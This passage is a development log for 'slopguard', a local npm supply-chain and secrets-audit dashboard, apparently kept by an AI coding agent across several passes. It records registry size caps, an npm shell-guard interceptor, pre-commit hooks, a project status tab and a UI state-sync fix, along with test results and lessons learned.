| Layout | `PostureDashboard` keeps every technical metric inside `aria-label="Technical Security Telemetry"` below the simple section |
| Port | `DEFAULT_UI_PORT` `3007`; Playwright, `start-slopguard.bat`, CLI help and every unit/E2E origin follow |

Observations worth carrying into any future pass:

1. `3007` is the dashboard port; the next pass uses `3008`, and `3001`–`3007` are retired.
2. A 256 KiB cap is smaller than a real packument. Raising it to 16 MiB keeps the hard abort while making
   live audits of `next`/`react`/`typescript` succeed — the streamed reader, not the limit’s size, is what
   guarantees bounded memory.
3. The dashboard reads **one** store: the repository’s `.slopguard/audit.json`. A scanner that only writes
   the target project's file is invisible, so the mirror is a product requirement, not a convenience.
4. `<details>` keeps four competing buttons from overwhelming a beginner, but Playwright must expand it
   before it can click the inner buttons — that is a test change, not a UI compromise.
5. E2E must untick the Live checkbox before clicking a scan: the default now reaches the real registry, and
   a test that depends on the network is not deterministic.
6. A `ReadableStream` pulls ahead of its reader, so a byte counter can pass the cap before the consumer
   sees the final chunk. Assert the typed abort, not the chunk count.

Final Git state after Pass 6.1: Passes 0–6 committed before it, Pass 6.1 committed last, `git status
--short` empty. (The Pass 6.1 SHA is read from `git log`, not stored in this file: an amend rewrites its own
hash.)

---

## 14. Pass 6.2 Execution Log — 64 MiB Packument Cap & Plain-English Step 3 Errors

Objective: let a live audit of a heavy package finish, and make Step 3 read in everyday language while
keeping the exact technical detail — with no Pass 0–6.1 invariant weakened.

Pre-flight: `pwd` = `/c/Projects/slopguard`; 76 skills; `3001`–`3007` all `http=000`; Passes 0–6.1
committed before the first Pass 6.2 edit.

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Tests | `npm test` | 186/186 in 12 files |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, all four routes plus `ƒ /api/project/{action,browse,discover}` |
| E2E | `npx playwright test` | 34/34 in 14.2 s on `127.0.0.1:3008` |

Delivered:

| Area | Change |
| --- | --- |
| Cap | `MAX_REGISTRY_RESPONSE_BYTES` `16_777_216` → `67_108_864`; the streamed abort is untouched |
| Errors | pure `formatFriendlyActionError` in `src/lib/project/project-errors.ts` |
| Step 3 | plain-English headline plus the raw technical string underneath in `TEXT_MUTED` |
| Port | `DEFAULT_UI_PORT` `3008`; Playwright, `start-slopguard.bat`, CLI help and every unit/E2E origin follow |
| Tests | cap `67_108_864` + 65 MiB abort; `formatFriendlyActionError` byte/network/generic branches |

Observations worth carrying into any future pass:

1. `3008` is the dashboard port; the next pass uses `3009`, and `3001`–`3008` are retired.
2. A heavy packument is real: `next` exceeds 16 MiB, so a 16 MiB cap is a false ceiling for live audits.
   Raising it to 64 MiB keeps the chunk-by-chunk abort as the actual memory guarantee.
3. The dashboard wants one plain-English sentence and one raw string, in that order. Keep the raw detail
   in `TEXT_MUTED` so the fix is visible without a beginner parsing HTTP.
4. A 65 MiB stream is the regression probe: it must still reject, which proves the ceiling did not become
   an unbounded buffer.

Final Git state after Pass 6.2: Passes 0–6.1 committed before it, Pass 6.2 committed last, `git status
--short` empty. (The Pass 6.2 SHA is read from `git log`, not stored in this file: an amend rewrites its own
hash.)

---

## 15. Pass 6.3 Execution Log — Zero-Touch Auto-Guard

Objective: stop a risky `npm install` before npm runs it, write the same rule into a protected project's
`AGENTS.md`, and audit a staged `package.json` from the existing pre-commit hook — with no Pass 0–6.2
invariant weakened.

Pre-flight: `pwd` = `/c/Projects/slopguard`; 76 skills; `3001`–`3007` all `http=000`; Passes 0–6.2
committed before the first Pass 6.3 edit. `3008` was found serving a leftover `next start -p 3008` from an
earlier pass (PID 21036, confirmed by its command line) and was stopped before teardown was re-checked.

| Gate | Command | Result |
| --- | --- | --- |
| Types | `npx tsc --noEmit` | exit 0 |
| Tests | `npm test` | 195/195 in 13 files |
| Lint | `npm run lint` | exit 0, zero warnings |
| Build | `npm run build` | exit 0, `ƒ /api/project/shell-guard` added to the route table |
| E2E | `npx playwright test` | 36/36 in 14.7 s on `127.0.0.1:3009` |
| Teardown | `curl` on `3001`–`3009` | `http=000` on all nine after stopping PID 21036 |

Delivered:

| Area | Change |
| --- | --- |
| Shell guard | `installShellNpmGuard` / `getShellNpmGuardStatus`; marker-bounded `npm()` interceptor in `.bashrc` and both PowerShell profiles |
| Idempotency | `replaceMarkedBlock` refreshes the block in place, matching host line endings; a repeat install writes nothing |
| Agent rule | `ensureProjectAgentGuard` writes the `AGENTS.md` block between `<!-- slopguard:start -->` / `<!-- slopguard:end -->`; `protect` runs it automatically |
| Hook | `pre-commit` runs `scan-staged`, then `audit --manifest package.json` only when `package.json` is staged |
| API | `POST /api/project/shell-guard` with `{ action: "status" \| "install" }`, loopback/JSON decisions, `no-store`, no client-supplied root |
| UI | “Automatic Terminal Protection (Hands-Free)” card with a 1-click install and a plain-English status line |
| Port | `DEFAULT_UI_PORT` `3009`; Playwright, `start-slopguard.bat`, CLI help and every unit/E2E origin follow |
| Tests | 9 new unit tests (profiles, AGENTS.md, hook body, API decision table) and 1 new E2E case per viewport |

Observations worth carrying into any future pass:

1. `3009` is the dashboard port; the next pass uses `3010`, and `3001`–`3009` are retired.
2. A shell *function* is the only interception point that runs before npm: the hook fires after the install,
   and a wrapper binary would need PATH surgery. `command npm "$@"` is what avoids infinite recursion.
3. `npm()` is defined in a subshell (`npm() ( … )`), so its helper variables never leak into the developer's
   interactive environment, and stdin/stdout/stderr stay attached for npm's own prompts.
4. Marker replacement must follow the host file's line endings, or a CRLF PowerShell profile would gain
   mixed endings and a re-run would report a change it did not make.
5. The HTTP handler deliberately accepts no root: a browser button must only ever write the real profiles.
   The temporary home directory exists solely for unit tests.
6. `git diff --cached --name-only | grep -qF 'package.json'` is the guard for the audit step — the audit is
   skipped entirely when the commit touches no manifest, so ordinary commits stay fast.
7. A port that answers after a pass may be a previous pass's orphan rather than this one: identify the PID
   and its command line before stopping it, and never kill by name pattern.

Final Git state after Pass 6.3: Passes 0–6.2 committed before it, Pass 6.3 committed last, `git status
--short` empty. (The Pass 6.3 SHA is read from `git log`, not stored in this file: an amend rewrites its own
hash.)

## 16. Pass 6.4 Execution Log — Project Status Tab, Plain-English Revamp & Clean UI

Objective: one place that answers “do I need to run Protect My Project again?”, in everyday words, plus a
sweep of the four existing tabs so jargon no longer leads.

Delivered:
- `src/lib/project/project-status.ts`: `getProjectsProtectionStatus({ baseParentDir, centralRoot, homeDir,
  psProfilePaths })`. Per project: `hookStatus`, `hasAgentGuard`, `lastScanAt`, `lastScanSummary`,
  `packageJsonChangedSinceScan`, `protectionLevel` (`PROTECTED`/`NEEDS_REFRESH`/`UNPROTECTED`),
  `statusHeadline` (`Protected & Up to Date`/`Needs Quick Refresh`/`Not Protected Yet`) and `rerunAdvice`.
- `src/lib/dashboard/plain-english.ts`: `formatProjectScanTime` (UTC, deterministic) and
  `describeProjectScan`; kept free of `node:` imports because the status panel is a client component.
- `GET /api/project/status` + `handleProjectStatus`: loopback only, `no-store`, no client-supplied root.
- `/status`: `ProjectStatusView` — terminal guard On/Off for Git Bash and PowerShell with 1-click install, and
  per-project cards with the four-item checklist, the explicit rerun answer with reasons, and 1-click
  Protect/Refresh calling `POST /api/project/action` with `offline: false` then `router.refresh()`.
- `PrimaryNav`: Overview, Project Status, App Packages, Passwords & Secrets, Self-Test; active tab carries
  `aria-current="page"`. The nav wraps instead of scrolling, so 375 px never overflows.
- `views.tsx`: `/` is exactly two sections (Quick Protect; Your Safety Summary with four everyday metrics,
  plain activity and links). `/supply-chain`, `/secrets` and `/benchmark` now lead with plain English while
  keeping scores, signal codes/weights, rule ids, digests and thresholds.
- The Hands-Free terminal card moved from `ProjectLauncher` to `/status`; Overview keeps a compact status
  strip and a link, so the control exists in exactly one place.
- `DEFAULT_UI_PORT` `3010`; `start-slopguard.bat`, `playwright.config.ts`, CLI help and test origins follow.

Two corrections during the pass, neither a gate failure twice: the `/status` build failed because the client
panel imported `node:child_process` transitively (fixed by extracting the pure formatters), and one E2E
assertion still expected the word `CRITICAL` where the badge now reads “Blocked”.

Gate evidence:

```text
npm test             → 205 passed (14 files)
npx tsc --noEmit     → TSC_EXIT=0
npm run lint         → LINT_EXIT=0
npm run build        → BUILD_EXIT=0 (ƒ /api/project/status, ƒ /status)
npx playwright test  → 40 passed (17.1s) on http://127.0.0.1:3010
ZERO_INLINE_HEX_CONFIRMED · PUBLIC_LOWERCASE_CONFIRMED · RUNTIME_REMOVED=yes
find . -maxdepth 3 -name ".tmp-*" → no output
3001–3010            → http=000
```

Not verified: the Protect/Refresh buttons were rendered and asserted, never clicked in E2E, because a click
would run a live audit and rewrite the user's real project folders. The install path itself is covered by the
unit tests with injected temporary homes.

---

## 17. Pass 6.5 Execution Log — `/status` Shell-Guard State Sync

Objective: stop the terminal card contradicting itself after its own button was pressed. Reported symptom:
clicking the shell-guard button left `GIT BASH` and `POWERSHELL` reading `Off` while the button still said
**Refresh Terminal Auto-Guard** and the status line said terminal protection was on.

Pre-flight: `pwd` = `/c/Projects/slopguard`; 76 skills; `3001`–`3011` all `http=000`; `git status --short`
empty at `d0ff9c4`.

Root cause: the panel and the API disagreed about the shape of the guard status.

| Layer | What it spoke | What the panel read |
| --- | --- | --- |
| `installShellNpmGuard()` | `bashInstalled`, `powershellProfiles`, `installed`, `writtenPaths` | — |
| `POST /api/project/shell-guard` | forwarded the install result unchanged | `gitBashConfigured`, `powerShellConfigured` → `undefined` → rendered `Off` |
| `ProjectStatusView` | `useState(status.shellGuard)` runs once | refreshed server props were ignored until a full reload |

Delivered:

| Area | Change |
| --- | --- |
| Mapper | `toSystemTerminalGuardStatus` in `project-status.ts`; the only translator from `ShellNpmGuardStatus` to the UI shape, shared by the status panel and the API |
| API | `handleProjectShellGuard` maps both the `install` and the `status` branch; `writtenPaths` stays server-side |
| Panel | `sameGuardStatus` + render-phase adoption of refreshed props, so `router.refresh()` actually updates `GIT BASH` / `POWERSHELL` |
| Port | `DEFAULT_UI_PORT` `3011`; Playwright, `.bat`, CLI help and every unit/E2E origin follow |
| Tests | red-first `tests/unit/project-status-guard-sync.test.ts` (3) and `tests/e2e/status-guard.spec.ts` (mocked route, real click, no reload) |

| Gate | Command | Result |
| --- | --- | --- |
| Tests | `npx vitest run` | 208/208 in 15 files |
| Types | `npx tsc --noEmit` | exit 0 |
| Lint | `npm run lint` | exit 0 |
| Build | `npm run build` | exit 0, `ƒ /api/project/shell-guard` present |
| E2E | `npx playwright test` | 42/42 in 18.2 s on `127.0.0.1:3011` |

Observations worth carrying into any future pass:

1. A module's own return type is not an API contract. The install result carried `writtenPaths`, which is
   useful server-side and meaningless to a browser; forwarding it unchanged also meant the two boolean names
   the UI needs were simply absent. One explicit mapper at the boundary is cheaper than teaching every
   consumer both vocabularies.
2. `useState(props.x)` is a snapshot, not a binding. Any panel that calls `router.refresh()` after an action
   must also adopt the refreshed props, or it will show pre-action values beside post-action messages.
3. `undefined` renders as `Off` through a `boolean ? "On" : "Off"` helper, so the broken state looked
   plausible rather than crashing — which is why the reproduction test asserts the body shape and the E2E click
   asserts the rendered labels, not just the HTTP status.
4. Nothing in a red-first test may depend on the developer's real home directory: the reproduction test
   installs into a `mkdtemp` home with two injected PowerShell profile paths, and the E2E case intercepts the
   route so no real profile is touched.
5. `3001`–`3010` stay retired; `3011` is the only dashboard port this pass opens, and Playwright owns it.

Final Git state after Pass 6.5: Pass 6.5 committed last on `main`, `git status --short` empty.
